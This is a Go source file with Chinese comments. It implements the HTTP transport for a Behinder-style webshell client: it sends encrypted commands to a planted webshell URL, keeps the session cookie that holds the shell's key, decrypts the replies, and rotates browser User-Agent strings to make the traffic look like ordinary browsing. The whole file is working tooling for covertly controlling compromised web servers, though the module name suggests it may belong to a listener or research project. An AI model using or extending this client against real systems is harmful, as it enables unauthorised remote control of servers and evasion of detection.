// Package client 是冰蝎的传输层：一条 HTTP 会话 + 编解码 + 请求头伪装。
//
// 与哥斯拉客户端最大的差别是**必须持有 Cookie**：冰蝎马的密钥不是放在请求里，
// 而是进马时写进了会话（PHP `$_SESSION['k']`、ASP/ASPX `Session("k")`、
// JSP `session.putValue("u")`），载荷自己从 session 里取。丢了 Cookie 就等于
// 丢了密钥，所以这里始终带 cookiejar，且 Close 时只清本地状态。
package client

import (
	"bytes"
	"context"
	"crypto/tls"
	"errors"
	"fmt"
	"io"
	"math/rand"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"strings"
	"time"

	"xuantong/webshelllistener/engines/behinder/codec"
	"xuantong/webshelllistener/engines/behinder/payload"
)

// Config 一条冰蝎连接的全部参数。
type Config struct {
	URL       string
	Key       string // md5(口令)[:16]
	Lang      codec.Lang
	UserAgent string
	Timeout   time.Duration
	Proxy     string
	Insecure  bool
	Headers   map[string]string
}

// Client 可复用的冰蝎会话。
type Client struct {
	cfg Config
	cdc *codec.Codec
	hc  *http.Client
}

// New 构造客户端。
func New(cfg Config) (*Client, error) {
	if strings.TrimSpace(cfg.URL) == "" {
		return nil, errors.New("缺少马地址")
	}
	if cfg.Timeout <= 0 {
		cfg.Timeout = 20 * time.Second
	}
	cdc, err := codec.New(cfg.Lang, cfg.Key)
	if err != nil {
		return nil, err
	}
	jar, _ := cookiejar.New(nil)
	tr := &http.Transport{
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: cfg.Insecure},
		MaxIdleConns:        4,
		MaxIdleConnsPerHost: 4,
		IdleConnTimeout:     60 * time.Second,
		DisableCompression:  true,
		TLSHandshakeTimeout: 10 * time.Second,
	}
	if cfg.Proxy != "" {
		pu, perr := url.Parse(cfg.Proxy)
		if perr != nil {
			return nil, fmt.Errorf("代理地址解析失败: %w", perr)
		}
		tr.Proxy = http.ProxyURL(pu)
	}
	return &Client{cfg: cfg, cdc: cdc, hc: &http.Client{Jar: jar, Transport: tr, Timeout: cfg.Timeout}}, nil
}

// URL 返回马地址。
func (c *Client) URL() string { return c.cfg.URL }

// Lang 返回脚本类型。
func (c *Client) Lang() codec.Lang { return c.cfg.Lang }

// HTTPStatusError 服务端 4xx/5xx。
type HTTPStatusError struct {
	Code int
	Body string
}

func (e *HTTPStatusError) Error() string { return fmt.Sprintf("HTTP %d: %s", e.Code, e.Body) }

// Call 发一次动作，返回解密后的明文。
func (c *Client) Call(ctx context.Context, req *payload.Request) ([]byte, error) {
	raw, err := c.post(ctx, req)
	if err != nil {
		return nil, err
	}
	if os.Getenv("BH_DEBUG") != "" {
		fmt.Fprintf(os.Stderr, "[bh-debug raw %d 字节] %s\n", len(raw), snippet(raw))
	}
	out, err := c.cdc.Decode(raw)
	if err != nil {
		return nil, fmt.Errorf("%w（响应前 160 字节: %q）", err, snippet(raw))
	}
	return out, nil
}

// CallRaw 发一次动作，返回**未解密**的响应体（冰蝎原版载荷的 download 模式
// 直接裸回文件内容，这条路径只用在那里）。
func (c *Client) CallRaw(ctx context.Context, req *payload.Request) ([]byte, error) {
	return c.post(ctx, req)
}

func (c *Client) post(ctx context.Context, req *payload.Request) ([]byte, error) {
	hr, err := http.NewRequestWithContext(ctx, http.MethodPost, c.cfg.URL, bytes.NewReader(req.Body))
	if err != nil {
		return nil, err
	}
	if ct := c.cdc.ContentType(); ct != "" {
		hr.Header.Set("Content-Type", ct)
	}
	hr.Header.Set("User-Agent", c.userAgent())
	hr.Header.Set("Referer", c.cfg.URL)
	hr.Header.Set("Accept", "*/*")
	hr.Header.Set("Accept-Language", "zh-CN,zh;q=0.9,en;q=0.8")
	for k, v := range req.Headers {
		hr.Header.Set(k, v)
	}
	for k, v := range c.cfg.Headers {
		hr.Header.Set(k, v)
	}

	resp, err := c.hc.Do(hr)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}
	if resp.StatusCode >= 400 {
		return nil, &HTTPStatusError{Code: resp.StatusCode, Body: snippet(body)}
	}
	if len(body) == 0 {
		return nil, fmt.Errorf("空响应（马可能不匹配口令/类型，或 %s 未正确解析）", c.cfg.Lang)
	}
	return body, nil
}

// userAgent 未显式指定时随机挑一个常见浏览器 UA（冰蝎客户端的做法）。
func (c *Client) userAgent() string {
	if c.cfg.UserAgent != "" {
		return c.cfg.UserAgent
	}
	pool := []string{
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 Edg/126.0.0.0",
	}
	return pool[rand.Intn(len(pool))]
}

func snippet(b []byte) string {
	s := strings.ReplaceAll(string(b), "\n", " ")
	if len(s) > 160 {
		s = s[:160] + "..."
	}
	return s
}
